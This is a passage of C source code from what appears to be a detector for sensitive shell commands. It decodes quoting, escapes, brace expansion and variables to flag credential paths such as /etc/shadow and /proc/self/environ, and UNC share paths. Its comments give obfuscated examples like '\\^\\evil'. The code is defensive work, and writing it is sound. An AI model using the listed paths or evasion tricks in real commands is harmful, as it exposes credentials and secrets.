/* The phrase for one path-like token, NULL when it names nothing sensitive.
 * Components are separated by '/', and by '\' once the caller has turned it
 * into '/'. "." is skipped and ".." steps back, so "/etc/x/../shadow" is
 * /etc/shadow. */
static const char *sens_path_phrase(const char *t, size_t n)
{
    const char *p = t;
    const char *end = t + n;
    const char *cs = NULL, *ns = NULL;
    size_t cl = 0, nl = 0;
    const char *st[SENS_PATH_DEPTH];
    size_t sl[SENS_PATH_DEPTH];
    unsigned char sproc[SENS_PATH_DEPTH];   /* the component can be "proc" */
    int depth = 0;
    int have_next = sens_comp_next(&p, end, &ns, &nl);
    while (have_next) {
        cs = ns; cl = nl;
        have_next = sens_comp_next(&p, end, &ns, &nl);
        int last = !have_next;
        if (cl == 1 && cs[0] == '.') continue;
        if (cl == 2 && cs[0] == '.' && cs[1] == '.') {
            if (depth > 0) depth--;
            continue;
        }
        const char *prev = depth > 0 ? st[depth - 1] : NULL;
        size_t prev_len = depth > 0 ? sl[depth - 1] : 0;
        int saw_proc = 0;
        for (int i = 0; i < depth; i++)
            if (sproc[i]) saw_proc = 1;
        int under_proc = depth >= 2 && sproc[depth - 2];
        if (sens_spend((size_t)depth + 1)) return SENS_COMPLEX;
        const char *ph = sens_comp_phrase(cs, cl, prev, prev_len, last, saw_proc);
        if (ph) return ph;
        /* Any length: the matcher is linear, and a glob with more positions
         * than it keeps marks (sens_glob_comp_phrase). */
        int glob = sens_has_glob(cs, cl);
        if (glob) {
            ph = sens_glob_comp_phrase(cs, cl, prev, prev_len, last, saw_proc, under_proc);
            if (ph) return ph;
        }
        /* Under a parent of only '*' a glob leaf needs three characters
         * that are not '*' ("*" + "/shado?" names, "*" + "/s*" does not). */
        int weak = 0;
        if (glob && prev) {
            size_t ps = 0, lf = 0;
            while (ps < prev_len && prev[ps] == '*') ps++;
            for (size_t k = 0; k < cl; k++) if (cs[k] != '*') lf++;
            weak = ps == prev_len && lf < 3;
        }
        if (prev && !weak && sens_has_glob(prev, prev_len)) {
            /* "/e*" + "/shadow", "/e?c" + "/shado?": the glob parent tried as
             * each parent that makes a name sensitive. */
            for (int i = 0; sens_glob_parents[i]; i++) {
                const char *pn = sens_glob_parents[i];
                if (pn[0] == '.' && prev[0] != '.' && prev[0] != '?' && prev[0] != '[') continue;
                int gm = sens_glob_match(prev, prev_len, pn, strlen(pn));
                if (gm < 0) return SENS_COMPLEX;
                if (!gm) continue;
                ph = glob ? sens_glob_comp_phrase(cs, cl, pn, strlen(pn), last, saw_proc, under_proc)
                          : sens_comp_phrase(cs, cl, pn, strlen(pn), last, saw_proc);
                if (ph) return ph;
            }
        }
        if (sens_work_out) return SENS_COMPLEX;
        if (depth == SENS_PATH_DEPTH) {
            memmove(st, st + 1, sizeof st[0] * (SENS_PATH_DEPTH - 1));
            memmove(sl, sl + 1, sizeof sl[0] * (SENS_PATH_DEPTH - 1));
            memmove(sproc, sproc + 1, sizeof sproc[0] * (SENS_PATH_DEPTH - 1));
            depth--;
        }
        st[depth] = cs;
        sl[depth] = cl;
        /* "/pro?/self/environ": a glob that can be "proc" counts as it */
        int pm = glob ? sens_glob_match(cs, cl, "proc", 4) : 0;   /* -1: too many positions */
        if (sens_spend(0)) return SENS_COMPLEX;                     /* the match spent the budget */
        sproc[depth] = (unsigned char)(sens_ci_eq(cs, cl, "proc") || pm != 0);
        depth++;
    }
    return sens_glob_path_sensitive(t, n) ? SENS_CRED : NULL;
}

/* One normalised reading of a segment's text: quotes (and the typographic
 * quotes PowerShell accepts) removed; a backslash removed (POSIX escape) or
 * turned into '/' (Windows separator); a backtick turned into a space (POSIX
 * substitution) or removed (PowerShell escape). With `ansi`, ANSI-C quoting
 * ($'...') is decoded where it really opens (sens_quote_step()), a NUL in it
 * dropped or, with SENS_ANSI_NUL_CUT, ending it, and inside double quotes as
 * well with SENS_ANSI_IN_DQ; the '$' of a locale string ($"...") is dropped.
 * Without it "$'" and "$\"" are read as plain text. The scan reads
 * all the readings, and the decoded ones only in addition to the plain one,
 * so none of them hides a name. */
#define SENS_ANSI 1
#define SENS_ANSI_NUL_CUT 2
#define SENS_ANSI_IN_DQ 4
static size_t sens_normalise(const char *seg, size_t n, char *out, int bs_sep, int bt_remove,
                             int ansi)
{
    size_t o = 0;
    SensQuote q = { 0, 0, 0, (ansi & SENS_ANSI_IN_DQ) != 0 };
    for (size_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)seg[i];
        int qs = ansi ? sens_quote_step(&q, seg, n, i) : 0;
        if (qs == 2) continue;   /* $"...": the '$' of a locale string */
        if (qs) {
            o = sens_ansi_c_x(seg, n, &i, out, o, n + 1, (ansi & SENS_ANSI_NUL_CUT) != 0);
            continue;
        }
        if (c == '\'' || c == '"') continue;
        if (c == 0xE2 && i + 2 < n && (unsigned char)seg[i + 1] == 0x80 &&
            (unsigned char)seg[i + 2] >= 0x98 && (unsigned char)seg[i + 2] <= 0x9E) {
            i += 2;
            continue;
        }
        if (c == '\\') { if (bs_sep) out[o++] = '/'; continue; }
        if (c == '`') { if (!bt_remove) out[o++] = ' '; continue; }
        out[o++] = (char)c;
    }
    out[o] = '\0';
    return o;
}

static int sens_is_word_break(char c)
{
    return c == ' ' || c == '\t' || c == '\n' || c == '\r' || c == ';' || c == '|' ||
           c == '&' || c == '<' || c == '>' || c == '(' || c == ')';
}

/* ----- Where a command opens a network share, read from its decoded words -----
 *
 * The text of a segment is decoded the way a shell reads it ('...', "...",
 * $'...' and backslashes resolved), into words, each tagged as an ordinary
 * word or the target of a redirection. A second reading keeps backslashes
 * (a Windows path). On the words: a UNC path (\\host\share or //host/share,
 * also after "--opt="). echo and printf only print their arguments, and
 * grep, sed and awk take a pattern or a script, which is data and not a
 * path. */

#define SENS_W_ARG 1
#define SENS_W_REDIR 2

/* Decodes seg[0..n) into out (room for 2 * n + 4 bytes); returns its length.
 * Each word is introduced by SENS_W_ARG or SENS_W_REDIR. bs_literal keeps
 * every backslash. */
static size_t sens_decode_words(const char *seg, size_t n, char *out, int bs_literal)
{
    size_t o = 0;
    int in_word = 0, redir = 0;
#define SENS_PUT(ch) do { if (!in_word) { out[o++] = (char)(redir ? SENS_W_REDIR : SENS_W_ARG); \
                                          in_word = 1; redir = 0; } out[o++] = (char)(ch); } while (0)
#define SENS_BEGIN() do { if (!in_word) { out[o++] = (char)(redir ? SENS_W_REDIR : SENS_W_ARG); \
                                          in_word = 1; redir = 0; } } while (0)
    for (size_t i = 0; i < n; i++) {
        char c = seg[i];
        if (c == '\'') {
            SENS_BEGIN();
            for (i++; i < n && seg[i] != '\''; i++) out[o++] = seg[i];
            continue;
        }
        if (c == '"') {
            SENS_BEGIN();
            for (i++; i < n && seg[i] != '"'; i++) {
                if (seg[i] == '\\' && i + 1 < n && !bs_literal && strchr("$`\"\\\n", seg[i + 1])) {
                    i++;
                    if (seg[i] == '\n') continue;
                }
                out[o++] = seg[i];
            }
            continue;
        }
        if (c == '$' && i + 1 < n && seg[i + 1] == '\'') {
            SENS_BEGIN();
            for (i += 2; i < n && seg[i] != '\''; i++) {
                if (seg[i] != '\\' || i + 1 >= n) { out[o++] = seg[i]; continue; }
                char e = seg[++i];
                switch (e) {
                case 'n': out[o++] = '\n'; break;
                case 't': out[o++] = '\t'; break;
                case 'r': out[o++] = '\r'; break;
                case 'a': out[o++] = '\a'; break;
                case 'b': out[o++] = '\b'; break;
                case 'f': out[o++] = '\f'; break;
                case 'v': out[o++] = '\v'; break;
                case 'e': case 'E': out[o++] = 0x1b; break;
                case 'x': {
                    int v = 0, k = 0;
                    while (k < 2 && i + 1 < n && isxdigit((unsigned char)seg[i + 1])) {
                        char h = seg[++i];
                        v = v * 16 + (h <= '9' ? h - '0' : (h | 0x20) - 'a' + 10);
                        k++;
                    }
                    if (k) out[o++] = (char)v;
                    break;
                }
                default:
                    if (e >= '0' && e <= '7') {
                        int v = e - '0', k = 1;
                        while (k < 3 && i + 1 < n && seg[i + 1] >= '0' && seg[i + 1] <= '7') {
                            v = v * 8 + (seg[++i] - '0');
                            k++;
                        }
                        out[o++] = (char)v;
                    } else out[o++] = e;
                }
            }
            continue;
        }
        if (c == '\\' && !bs_literal && i + 1 < n) {
            i++;
            if (seg[i] != '\n') SENS_PUT(seg[i]);
            continue;
        }
        if (c == ' ' || c == '\t' || c == '\n' || c == '\r' || c == '(' || c == ')' ||
            c == ';' || c == '&' || c == '|') {
            in_word = 0;
            continue;
        }
        if (c == '<' || c == '>') {
            in_word = 0;
            while (i + 1 < n && (seg[i + 1] == '<' || seg[i + 1] == '>' || seg[i + 1] == '&' ||
                                 seg[i + 1] == '|'))
                i++;
            redir = !(i + 1 < n && seg[i + 1] == '(');
            continue;
        }
        SENS_PUT(c);
    }
#undef SENS_PUT
#undef SENS_BEGIN
    return o;
}

static int sens_is_sep(char c) { return c == '/' || c == '\\'; }

/* ----- Brace expansion: the shell turns "{a,b}" into several words ----- */

/* A brace word is listed in full: its words up to SENS_ALT_LEN - 1 bytes
 * (the chat sends the classifier nothing longer), at most SENS_ALT_MAX of
 * them, at most SENS_BRACE_COMMAS + 1 alternatives in one group. Past any of
 * these the word is not listed and the line is marked. */
#define SENS_ALT_LEN 1024
#define SENS_ALT_MAX 64
#define SENS_BRACE_COMMAS 63

/* A brace sequence body b[0..n) ("x..y" or "x..y..step"), as bash reads it:
 * both ends integers (an optional sign, leading zeros, at most nine further
 * digits) or both single letters; the step any integer with any number of
 * leading zeros ("{w..w..0000000001}"), one past nine digits read as larger
 * than any range. Fills *from, *to, *step (at least 1), *alpha and *width
 * (the zero-padded width, 0 for none; at most SENS_SEQ_WIDTH_MAX + 1, and
 * sens_brace_expand() refuses a wider one). 1 when it is one. The first pass
 * stops at the first byte no sequence holds, so nested groups ("{a,{b..c}}")
 * cost no more than their length together. */
#define SENS_SEQ_WIDTH_MAX 20
static int sens_brace_seq(const char *b, size_t n, long *from, long *to, long *step, int *alpha,
                          int *width)
{
    const char *part[3];
    size_t plen[3];
    int np = 0;
    size_t s0 = 0;
    for (size_t i = 0; i < n; i++)
        if (!(isalnum((unsigned char)b[i]) || b[i] == '.' || b[i] == '+' || b[i] == '-')) return 0;
    for (size_t i = 0; i + 1 < n; i++) {
        if (b[i] != '.' || b[i + 1] != '.') continue;
        if (np >= 2) return 0;
        part[np] = b + s0;
        plen[np] = i - s0;
        np++;
        i++;
        s0 = i + 1;
    }
    if (np == 0) return 0;
    part[np] = b + s0;
    plen[np] = n - s0;
    np++;
    long v[3] = { 0, 0, 1 };
    int pad = 0, isnum[3] = { 0, 0, 0 };
    for (int k = 0; k < np; k++) {
        const char *q = part[k];
        size_t l = plen[k], d = 0;
        int neg = 0;
        if (l > 0 && (q[0] == '-' || q[0] == '+')) { neg = q[0] == '-'; d = 1; }
        if (l > d) {
            int ok = 1;
            for (size_t j = d; j < l; j++)
                if (!isdigit((unsigned char)q[j])) { ok = 0; break; }
            size_t z = d;   /* past the leading zeros, keeping one digit */
            while (ok && z + 1 < l && q[z] == '0') z++;
            if (ok && l - z > 9 && k < 2) return 0;
            if (ok) {
                long x = 0;
                if (l - z > 9) x = 1000000000L;   /* a step past any range */
                else for (size_t j = z; j < l; j++) x = x * 10 + (q[j] - '0');
                isnum[k] = 1;
                v[k] = neg ? -x : x;
                if (k < 2 && l - d > 1 && q[d] == '0') {
                    int w = l > SENS_SEQ_WIDTH_MAX ? SENS_SEQ_WIDTH_MAX + 1 : (int)l;
                    if (w > pad) pad = w;
                }
                continue;
            }
        }
        if (k < 2 && l == 1 && isalpha((unsigned char)q[0])) { v[k] = (unsigned char)q[0]; continue; }
        return 0;
    }
    if (isnum[0] != isnum[1]) return 0;
    if (np == 3 && !isnum[2]) return 0;
    *from = v[0];
    *to = v[1];
    *step = v[2] < 0 ? -v[2] : (v[2] == 0 ? 1 : v[2]);
    *alpha = !isnum[0];
    *width = pad;
    return 1;
}

/* The first brace group of w[0..n) the shell would expand and that does not
 * follow a '$': a list (a top-level comma) or a sequence ("{x..y}"). Its '{'
 * at *open, its '}' at *close, up to SENS_BRACE_COMMAS comma positions in
 * comma[], the number of commas in *nc (0 for a sequence; more than
 * SENS_BRACE_COMMAS means comma[] holds only the first ones, and
 * sens_brace_expand() refuses it). 1 when found, 0 when not, -1 when there
 * is no memory to tell (callers fail closed).
 *
 * One pass with a stack of the open braces: each '}' closes the newest open
 * one, each comma counts for it, and the group with the earliest '{' wins.
 * A second pass over that group alone collects its commas. Linear in n: a
 * word of a thousand unclosed braces costs no more than its length. */
typedef struct { size_t open, commas; } SensBraceOpen;

static int sens_brace_group(const char *w, size_t n, size_t *open, size_t *close, size_t *comma,
                            size_t *nc)
{
    SensBraceOpen local[64];
    SensBraceOpen *st = local, *heap = NULL;
    size_t cap = sizeof local / sizeof local[0], sp = 0;
    size_t best = (size_t)-1, best_close = 0;
    for (size_t j = 0; j < n; j++) {
        char ch = w[j];
        if (ch == '{') {
            if (sp == cap) {
                /* deeper than the local stack: room for every brace left */
                SensBraceOpen *big = (SensBraceOpen *)malloc(sizeof *big * (sp + (n - j)));
                if (!big) { free(heap); return -1; }
                memcpy(big, st, sizeof *big * sp);
                free(heap);
                st = heap = big;
                cap = sp + (n - j);
            }
            st[sp].open = j;
            st[sp].commas = 0;
            sp++;
        } else if (ch == ',' && sp > 0) {
            st[sp - 1].commas++;
        } else if (ch == '}' && sp > 0) {
            SensBraceOpen g = st[--sp];
            long a, z, step;
            int al, wd;
            if (g.open < best && !(g.open > 0 && w[g.open - 1] == '$') &&
                (g.commas > 0 ||
                 sens_brace_seq(w + g.open + 1, j - g.open - 1, &a, &z, &step, &al, &wd))) {
                best = g.open;
                best_close = j;
            }
            /* nothing older is still open: no earlier '{' can win now */
            if (sp == 0 && best != (size_t)-1) break;
        }
    }
    free(heap);
    if (best == (size_t)-1) return 0;
    size_t depth = 0, c = 0;
    for (size_t j = best + 1; j < best_close; j++) {
        if (w[j] == '{') depth++;
        else if (w[j] == '}') depth--;
        else if (w[j] == ',' && depth == 0) { if (c < SENS_BRACE_COMMAS) comma[c] = j; c++; }
    }
    *open = best;
    *close = best_close;
    *nc = c;
    return 1;
}

/* 1 when the word holds a brace list ("{a,b}") or sequence ("{x..y}") the
 * shell would expand. Fails closed: 1 also when the work budget is already
 * gone or the memory to tell is missing, so a printf option word is never
 * read as plain text on a line the rules could not finish. */
int sens_has_brace_list(const char *w, size_t n)
{
    size_t o, c, cm[SENS_BRACE_COMMAS], nc;
    if (sens_work_out) return 1;
    return sens_brace_group(w, n, &o, &c, cm, &nc) != 0;
}

/* The words one brace-bearing word expands to, in order, one per alternative
 * (nested and repeated groups multiply). Returns 0 when it holds more than
 * `cap` words, a group has more than SENS_BRACE_COMMAS + 1 alternatives, a
 * word is longer
 * than SENS_ALT_LEN - 1 or the work budget runs out: the caller fails closed
 * and marks the line. The one exception: a numeric sequence that is the
 * whole word ("{1..100}") stands for its two ends when it is longer than
 * `cap`, because every word it makes is a number, which no rule names. */
static int sens_brace_expand(const char *w, size_t n, char (*out)[SENS_ALT_LEN], int cap,
                             int *cnt, int depth)
{
    size_t o, c, cm[SENS_BRACE_COMMAS], nc;
    if (depth > 8) return 0;
    if (sens_spend(n + 1)) return 0;
    int found = sens_brace_group(w, n, &o, &c, cm, &nc);
    if (found < 0) return 0;
    if (!found) {
        if (n >= SENS_ALT_LEN || *cnt >= cap) return 0;
        memcpy(out[*cnt], w, n);
        out[*cnt][n] = '\0';
        (*cnt)++;
        return 1;
    }
    size_t pre = o, suf = n - c - 1;
    char tmp[SENS_ALT_LEN];
    if (nc == 0) {
        long a, z, st;
        int al, wd;
        (void)sens_brace_seq(w + o + 1, c - o - 1, &a, &z, &st, &al, &wd);
        long count = (a <= z ? z - a : a - z) / st + 1;
        int ends = count > cap;
        if (ends && (al || pre > 0 || suf > 0)) return 0;
        if (wd > SENS_SEQ_WIDTH_MAX) return 0;   /* wider than the number buffer */
        long dir = a <= z ? st : -st;
        for (long k = 0, v = a; k < count; k++, v += dir) {
            if (ends && k > 0 && k < count - 1) continue;
            char num[24];
            int len = al ? snprintf(num, sizeof num, "%c", (char)v)
                         : snprintf(num, sizeof num, "%0*ld", wd, v);
            if (len < 0 || pre + (size_t)len + suf >= sizeof tmp) return 0;
            memcpy(tmp, w, pre);
            memcpy(tmp + pre, num, (size_t)len);
            memcpy(tmp + pre + (size_t)len, w + c + 1, suf);
            if (!sens_brace_expand(tmp, pre + (size_t)len + suf, out, cap, cnt, depth + 1)) return 0;
            if (ends && k == 0) { k = count - 2; v = a + dir * (count - 2); }
        }
        return 1;
    }
    if (nc > SENS_BRACE_COMMAS) return 0;
    size_t start = o + 1;
    for (size_t k = 0; k <= nc; k++) {
        size_t end = k < nc ? cm[k] : c;
        size_t alt = end - start;
        if (pre + alt + suf >= sizeof tmp) return 0;
        memcpy(tmp, w, pre);
        memcpy(tmp + pre, w + start, alt);
        memcpy(tmp + pre + alt, w + c + 1, suf);
        if (!sens_brace_expand(tmp, pre + alt + suf, out, cap, cnt, depth + 1)) return 0;
        start = end + 1;
    }
    return 1;
}

/* The host of what follows "\\" (or "//"): h[0..rem). Notes it and returns 1;
 * 0 for a local form (\\?\C:\x, \\.\C:). "\\?\" and "\\.\" are the device
 * namespace: network unless a drive letter follows ("\\?\UNC\host" names a
 * host, "\\?\GLOBALROOT\Device\Mup\host" reaches one through the redirector). */
static int sens_unc_host(const char *h, size_t rem)
{
    int device = 0;
    if (rem > 1 && (h[0] == '?' || h[0] == '.') && sens_is_sep(h[1])) {
        h += 2;
        rem -= 2;
        device = 1;
        if (rem >= 2 && isalpha((unsigned char)h[0]) && h[1] == ':') return 0;
        if (rem >= 4 && ci_memcmp(h, "UNC", 3) == 0 && sens_is_sep(h[3])) {
            h += 4;
            rem -= 4;
            device = 0;
        }
    }
    if (rem == 0) { if (device) sens_note_net(NULL, 0); return device; }
    size_t hl = 0;
    while (hl < rem && !sens_is_sep(h[hl])) hl++;
    if (hl == 0) return 0;
    /* \\localhost\c$ and \\127.0.0.1\x name this machine */
    if (!device && sens_is_loopback(h, hl)) return 1;
    sens_note_net(h, hl);
    return 1;
}

/* A UNC path named by one decoded word: notes the host and returns 1. A
 * backslash pair followed by anything but a separator counts wherever it
 * stands in the word ("x,\\h\s", "-Path:\\h\s", "FileSystem::\\h\s", and a
 * host spelled with a caret, a %VAR% or a ${var}); the forward-slash form only
 * at the start of the word, or after an option's "=". With `strict` (a word
 * read with its variables taken out) the forward-slash form needs a share
 * after the host: "/$USER/x" is "//x", which names no share. */
static int sens_word_unc_core_x(const char *t, size_t n, int strict)
{
    for (size_t i = 0; i + 1 < n; i++) {
        if (t[i] != '\\' || t[i + 1] != '\\') continue;
        size_t k = i;
        while (k < n && sens_is_sep(t[k])) k++;
        /* "C:\\Users": a drive path whose backslash was doubled */
        if (i >= 2 && t[i - 1] == ':' && isalpha((unsigned char)t[i - 2]) &&
            (i == 2 || !isalnum((unsigned char)t[i - 3]))) {
            i = k - 1;
            continue;
        }
        /* "a\\b", "%p\\n", "{{.Names}}\\t", ".\\x": a doubled backslash that
         * follows a name character is a local path or an escape. A UNC path
         * starts at a word or path-component start. */
        if (i > 0 && (isalnum((unsigned char)t[i - 1]) || strchr("._-/%}*", t[i - 1]))) {
            i = k - 1;
            continue;
        }
        if (k >= n) break;
        return sens_unc_host(t + k, n - k);
    }
    size_t k = 0;
    int bs = 0;
    while (k < n && sens_is_sep(t[k])) {
        if (t[k] == '\\') bs = 1;
        k++;
    }
    if (k < 2 || k >= n || (!bs && k > 2)) return 0;
    const char *h = t + k;
    size_t rem = n - k;
    if (!((h[0] == '?' || h[0] == '.') && rem > 1 && sens_is_sep(h[1])) &&
        !(isalnum((unsigned char)h[0]) || h[0] == '['))
        return 0;
    if (strict && !bs) {
        size_t hl = 0;
        while (hl < rem && !sens_is_sep(h[hl])) hl++;
        size_t sh = hl;
        while (sh < rem && sens_is_sep(h[sh])) sh++;
        if (sh >= rem) return 0;
    }
    return sens_unc_host(h, rem);
}

static int sens_word_unc_core(const char *t, size_t n) { return sens_word_unc_core_x(t, n, 0); }

/* The word with the shell's and cmd's escapes and expansions taken out: ^
 * and ` characters, "" pairs, %NAME% groups, and the variables $NAME,
 * ${...}, $env:NAME and the special parameters $* $@ $1..$9 $! $# $? $$ $-
 * (read as empty). A UNC path written as "\\^\\evil", "\\%X%\\evil" or
 * "$Q\\evil" is one again, and so is "/etc/shadow$*". */
static size_t sens_word_unescaped(const char *t, size_t n, char *out, size_t cap)
{
    size_t o = 0;
    (void)sens_spend(n + 1);
    for (size_t i = 0; i < n && o + 1 < cap; i++) {
        if (t[i] == '^' || t[i] == '`') continue;
        if (t[i] == '"' && i + 1 < n && t[i + 1] == '"') { i++; continue; }
        if (t[i] == '%') {
            size_t j = i + 1;
            while (j < n && t[j] != '%' && !isspace((unsigned char)t[j])) j++;
            if (j < n && t[j] == '%' && j > i + 1) { i = j; continue; }
        }
        if (t[i] == '$' && i + 1 < n) {
            size_t j = i + 1;
            if (t[j] == '{') {
                size_t d = 1, k = j + 1;
                for (; k < n && d > 0; k++) {
                    if (t[k] == '{') d++;
                    else if (t[k] == '}' && --d == 0) break;
                }
                if (k < n) {
                    /* "${X:-word}", "${X=word}", "${X:+word}": read as the word */
                    size_t q = j + 1;
                    if (n - q > 4 && ci_memcmp(t + q, "env:", 4) == 0) q += 4;
                    q += var_name_len(t + q, t + k);
                    if (q < k && t[q] == ':') q++;
                    if (q < k && strchr("-=+", t[q])) {
                        for (q++; q < k && o + 1 < cap; q++) out[o++] = t[q];
                    }
                    i = k;
                    continue;
                }
            } else if ((t[j] && strchr("*@!#?$-", t[j])) || (t[j] >= '1' && t[j] <= '9')) {
                i = j;
                continue;
            } else {
                if (n - j > 4 && ci_memcmp(t + j, "env:", 4) == 0) j += 4;
                size_t nl = var_name_len(t + j, t + n);
                if (nl > 0) { i = j + nl - 1; continue; }
            }
        }
        out[o++] = t[i];
    }
    out[o] = '\0';
    return o;
}

/* A UNC path named by one decoded word (see sens_word_unc_core), also read
 * with its escapes and variables removed, and through each alternative of a
 * brace list or sequence. */
static int sens_word_unc(const char *t, size_t n)
{
    if (sens_spend(n + 1)) return 1;
    if (sens_word_unc_core(t, n)) return 1;
    char buf[SENS_ALT_LEN * 2];
    if (n > 0 &&
        (memchr(t, '^', n) || memchr(t, '`', n) || memchr(t, '%', n) || memchr(t, '"', n) ||
         memchr(t, '$', n))) {
        /* The copy is never longer than the word. */
        char *u = n < sizeof buf ? buf : (char *)malloc(n + 1);
        if (!u) { sens_net_unread = 1; sens_note(SENS_COMPLEX); return 1; }
        size_t m = sens_word_unescaped(t, n, u, n + 1);
        int hit = m != n && sens_word_unc_core_x(u, m, 1);
        if (u != buf) free(u);
        if (hit) return 1;
    }
    if (sens_has_brace_list(t, n)) {
        char (*alts)[SENS_ALT_LEN] = (char (*)[SENS_ALT_LEN])malloc((size_t)SENS_ALT_MAX * SENS_ALT_LEN);
        int cnt = 0, hit = 0;
        if (!alts || !sens_brace_expand(t, n, alts, SENS_ALT_MAX, &cnt, 0)) {
            /* too many alternatives, too long, or the budget is gone */
            free(alts);
            sens_net_unread = 1;
            sens_note(SENS_COMPLEX);
            return 1;
        }
        for (int i = 0; i < cnt; i++) {
            size_t al = strlen(alts[i]);
            if (!hit && sens_word_unc_core(alts[i], al)) hit = 1;
            if (!hit && al < sizeof buf && memchr(alts[i], '$', al)) {
                size_t m = sens_word_unescaped(alts[i], al, buf, sizeof buf);
                if (m != al && sens_word_unc_core_x(buf, m, 1)) hit = 1;
            }
        }
        free(alts);
        return hit;
    }
    return 0;
}

/* The short options of a pattern command (in the order of the greps[] list
 * of sens_scan_unc_reading()): `vals` the letters that take a value,
 * attached or in the next word, besides 'e' and 'f'; `opt_vals` those whose
 * value is optional and only ever attached. A command with no `vals` has no
 * pattern slot. Wide where unsure: a letter read as taking a value whose
 * next word is not one only reads that word as a path. */
typedef struct {
    const char *vals;
    const char *opt_vals;
    int awk;
} SensPatOpts;

static const SensPatOpts sens_pat_opts[] = {
    { "ABCDdmX", NULL, 0 },            /* grep */
    { "ABCDdmX", NULL, 0 },            /* egrep */
    { "ABCDdmX", NULL, 0 },            /* fgrep */
    { "ABCEdgjMmrTt", NULL, 0 },       /* rg */
    { NULL, NULL, 0 },                 /* ag */
    { NULL, NULL, 0 },                 /* ack */
    { "l", "i", 0 },                   /* sed */
    { "FvilW", "dDopL", 1 },           /* awk */
    { "FvilW", "dDopL", 1 },           /* gawk */
    { "FvilW", "dDopL", 1 },           /* mawk */
    { "ABCDdmX", NULL, 0 },            /* zgrep */
};

/* The words one reading splits into. `exempt` -1 decides echo's and
 * printf's exemption from the command word; 0 or 1 imposes it (a part of
 * the line read on its own takes the whole line's). Returns it. */
static int sens_scan_unc_reading(const char *d, size_t m, int bs_reading, int exempt)
{
    /* The command word: past assignments and the shell's own keywords. */
    int cmd_exempt = 0;    /* echo, printf: every plain word is data */
    int pat_cmd = 0;       /* grep, sed, awk: the first plain word is a pattern or script */
    int seen_cmd = 0, skip_next = 0, pat_left = 0, path_next = 0, opts_done = 0;
    int val_next = 0;      /* the next word is an option's value: read as a path */
    int is_awk = 0;
    const SensPatOpts *po = NULL;
    const char *pat_w = NULL;   /* the plain word taken as the pattern */
    size_t pat_n = 0;
    for (size_t i = 0; i < m;) {
        int kind = (unsigned char)d[i];
        size_t st = i + 1;
        size_t e = st;
        while (e < m && (unsigned char)d[e] != SENS_W_ARG && (unsigned char)d[e] != SENS_W_REDIR) e++;
        const char *t = d + st;
        size_t n = e - st;
        i = e;
        if (!seen_cmd && kind == SENS_W_ARG) {
            static const char *const peel[] = {
                "{", "}", "!", "exec", "builtin", "command", "if", "then", "else", "elif", "while",
                "until", "do", "time", "nohup", "env", NULL
            };
            int isassign = 0;
            if (n > 0 && (isalpha((unsigned char)t[0]) || t[0] == '_')) {
                size_t k = 0;
                while (k < n && (isalnum((unsigned char)t[k]) || t[k] == '_')) k++;
                isassign = k < n && t[k] == '=';
            }
            int peeled = 0;
            for (int k = 0; peel[k]; k++)
                if (strlen(peel[k]) == n && memcmp(peel[k], t, n) == 0) peeled = 1;
            if (!isassign && !peeled) {
                size_t bl2;
                const char *b = strip_path(t, n, &bl2);
                static const char *const greps[] = {
                    "grep", "egrep", "fgrep", "rg", "ag", "ack", "sed", "awk", "gawk", "mawk", "zgrep", NULL
                };
                seen_cmd = 1;
                /* The command word is a path too: "\\\\h\\s\\x.exe" runs a program
                 * from a share. */
                int cmd_unc = 0;
                if (bs_reading && sens_caret_ruleset) {
                    /* cmd and PowerShell end a command name at a backslash:
                     * "dir\\h\s" is dir with the argument \\h\s. */
                    size_t k = 0;
                    while (k < n && isalnum((unsigned char)t[k])) k++;
                    if (k > 0 && k + 1 < n && t[k] == '\\' && t[k + 1] == '\\')
                        cmd_unc = sens_word_unc_core(t + k, n - k);
                }
                if (!cmd_unc) (void)sens_word_unc(t, n);
                if (exempt >= 0) cmd_exempt = exempt;
                else if (sens_ci_eq(b, bl2, "echo") || sens_ci_eq(b, bl2, "printf")) cmd_exempt = 1;
                for (int k = 0; greps[k]; k++)
                    if (sens_ci_eq(b, bl2, greps[k])) po = &sens_pat_opts[k];
                /* a command whose value-taking letters are not known (ag,
                 * ack) has no pattern slot: every word is read as a path */
                pat_cmd = po != NULL && po->vals != NULL;
                is_awk = pat_cmd && po->awk;
                pat_left = pat_cmd ? 1 : 0;
                continue;
            }
        } else if (seen_cmd && kind == SENS_W_ARG && pat_cmd) {
            /* The pattern or script: the first plain word, unless an option
             * gives one. "-e P", "-eP", "-ie P", "--regexp=P", "--expression
             * P" give a pattern (data); "-f F", "-fF", "--file F" give a
             * file of patterns, a path like any other. In a cluster, a
             * letter that takes a value ends it ("-tmake": the value is
             * "make"); its value, attached or the next word, is read as a
             * path. An "-e" or "-f" after the first plain word (grep, rg and
             * sed permute) makes that word a file: it is read as a path
             * then. Words after "--", and for awk every word after its
             * program, are operands. */
            int gives = 0;   /* this word gives the pattern by an option */
            if (skip_next) { skip_next = 0; continue; }
            if (path_next) {
                path_next = 0;
            } else if (val_next) {
                val_next = 0;
            } else if (!opts_done && tok_eq(t, n, "--")) {
                opts_done = 1;
            } else if (!opts_done && n > 2 && t[0] == '-' && t[1] == '-') {
                const char *eq = memchr(t, '=', n);
                size_t nl = eq ? (size_t)(eq - t) : n;
                if (tok_eq(t, nl, "--regexp") || tok_eq(t, nl, "--expression") ||
                    tok_eq(t, nl, "--source")) {
                    gives = 1;
                    if (!eq) skip_next = 1;
                } else if (tok_eq(t, nl, "--file") || (is_awk && tok_eq(t, nl, "--exec"))) {
                    gives = 1;
                    if (!eq) path_next = 1;
                }
            } else if (!opts_done && n > 1 && t[0] == '-') {
                for (size_t j = 1; j < n; j++) {
                    char c = t[j];
                    if (c == 'e' || c == 'f' || (is_awk && c == 'E')) {
                        gives = 1;
                        if (j + 1 == n) {
                            if (c == 'e') skip_next = 1;
                            else path_next = 1;
                        } else if (c != 'e') {
                            (void)sens_word_unc(t + j + 1, n - j - 1);
                        }
                        break;
                    }
                    if (strchr(po->vals, c)) {
                        /* a required value: attached, or the next word */
                        if (j + 1 == n) val_next = 1;
                        break;
                    }
                    if (po->opt_vals && strchr(po->opt_vals, c) && j + 1 < n)
                        break;   /* an optional value, attached only */
                }
            } else if (pat_left > 0) {
                pat_left--;
                pat_w = t;
                pat_n = n;
                if (is_awk) opts_done = 1;   /* awk reads no option after its program */
                continue;
            }
            if (gives) {
                pat_left = 0;
                if (pat_w) {
                    /* the word taken as the pattern was a file */
                    (void)sens_word_unc(pat_w, pat_n);
                    pat_w = NULL;
                }
            }
        }
        int data = seen_cmd && kind == SENS_W_ARG;   /* a plain argument, not a redirect target */
